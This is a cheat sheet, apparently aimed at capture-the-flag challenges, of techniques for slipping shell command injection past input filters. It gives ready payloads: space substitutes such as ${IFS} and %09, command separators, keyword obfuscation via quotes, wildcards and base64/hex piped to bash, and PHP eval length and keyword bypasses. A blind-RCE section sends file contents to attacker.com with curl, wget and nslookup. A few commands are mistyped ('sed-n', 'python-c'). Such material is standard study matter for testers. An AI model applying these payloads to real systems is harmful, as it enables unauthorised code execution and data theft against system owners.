# A Comprehensive Guide to Techniques for Bypassing Command Injection

## Bypassing spaces

| Method | Example | Description |
|------|------|------|
| `${IFS}` | `cat${IFS}flag.php` | Internal field delimiter (default: space/Tab/newline) |
| `$IFS$9` | `cat$IFS$9flag.php` | `$9` represents the 9th positional argument (empty) in the current shell, to prevent ambiguity in variable names |
| `${IFS}` + variable | `a=$IFS;cat${a}flag` | reference after assignment |
| `<` | `cat<flag.php` | Use redirection instead of spaces |
| `%09` | `cat%09flag.php` | URL encoding of the Tab |
| `%0a` | `cat%0aflag.php` | line break character |
| `{cat,flag.php}` | `{cat,flag.php}` | Bash brace expansion (only Bash) |
| `%0d` | `cat%0dflag.php` | Enter character |

### Space-Bypass Selection Strategy
1.**Option**`$IFS$9` — offers the best compatibility
2.**Alternative**`<` — concise, but `<` may be filtered out in certain contexts
3.**URL scenario**Use `%09` or `%0a`

## Command Separator

| Separator | Example | Description |
|--------|------|------|
| `;` | `id;cat flag` | Sequential execution |
| `&&` | `id && cat flag` | Execute only after the preceding operation succeeds |
| `\|\|` | `id \|\| cat flag` | Execute the subsequent action only if the preceding one fails |
| `\|` | `id \| cat flag` | Pipe |
| `%0a` | `id%0acat flag` | Execute on a new line |
| `%0d%0a` | `id%0d%0acat flag` | CRLF |

## Command/Keyword Bypassing

### String Concatenation
```bash
c'a't flag.php       # String concatenation using single quotes
c"a"t flag.php       # String concatenation using double quotes
c\at flag.php        # Backslash escape sequence
```

### Variable String Concatenation
```bash
a=c;b=at;$a$b flag.php
a=fl;b=ag;cat /$a$b
```

###asterisk wildcard
```bash
cat /f???.php        # ? Matches a single character
cat /f*              # * Matches any character
/bin/ca? /etc/pas?d  # It can also be used in the path.
cat /f[a-z]ag.php    # class of character
```

###base64 encoding
```bash
echo Y2F0IGZsYWcucGhw | base64 -d | bash
# Y2F0IGZsYWcucGhw = "cat flag.php"
```

###hex encoding
```bash
echo 63617420666c61672e706870 | xxd -r -p | bash
# 63617420666c61672e706870 = "cat flag.php"
```

### Use an alternative command that is not prohibited

| Goal | Original Command | Alternative Command |
|------|--------|---------|
| Reading files | cat | more / less / head / tail / tac / nl / od / xxd / sort / rev / paste / diff |
| Read the file | `cat flag` | `sed-n '1,100p' flag` | `awk '{print}' flag` |
| Search for files | find | ls-la / dir / echo / locate |
| Download | wget | curl / nc / python-c 'import urllib...' |
| Writing files | echo> | tee / printf / python-c |

## Blind RCE Exploitation (Blind RCE)

When the result of the command execution is not visible:

### 1. DNS Offload
```bash
curl http://attacker.com/$(cat flag.php | base64)
nslookup $(cat flag.php).attacker.com
```

### 2. HTTP Outbound Traffic
```bash
curl http://attacker.com/?data=$(cat flag.php | base64)
wget http://attacker.com/?data=$(cat flag.php | base64)
```

### 3. Write the file to an accessible path
```bash
cat flag.php > /var/www/html/flag.txt
# Then, have the browser access http://target/flag.txt.
```

### 4. Writing to environment variables/temporary files
```bash
cp flag.php /tmp/flag
# Then, using another vulnerability, read /tmp/flag.
```

### 5. Time-blind injection
```bash
if [ $(cat flag.php | head -c 1) = 'N' ]; then sleep 3; fi
# Character-by-character brute-force attack
```

## Special Bypass Techniques for PHP eval

### Space Filtering in the `eval` Scenario

```php
// When `eval($cmd)` is executed and the spaces in `$cmd` are filtered out
system("cat<flag.php");      // redirect
system("cat${IFS}flag.php"); // IFS
system("cat$IFS$9flag.php"); // IFS + location parameters
```

### Bypassing Length Restrictions

```php
// When there is a limit on the parameter length (e.g., strlen> 18)
// Using PHP variable expansion
?a=system&b=cat flag.php
// eval($_GET[a]($_GET[b]));
```

### The `flag` keyword has been replaced.

```php
// When the "flag" is replaced with a space
// Using wildcards
cat /f*          # * Match flag
cat /fl?g.php    # ? Matches a single character
cat /fla?.php
// Use path stitching
cat /fl''ag.php  # String concatenation with an empty string
cat /fl\ag.php   # Backslash (which may be interpreted as an escape character)
```
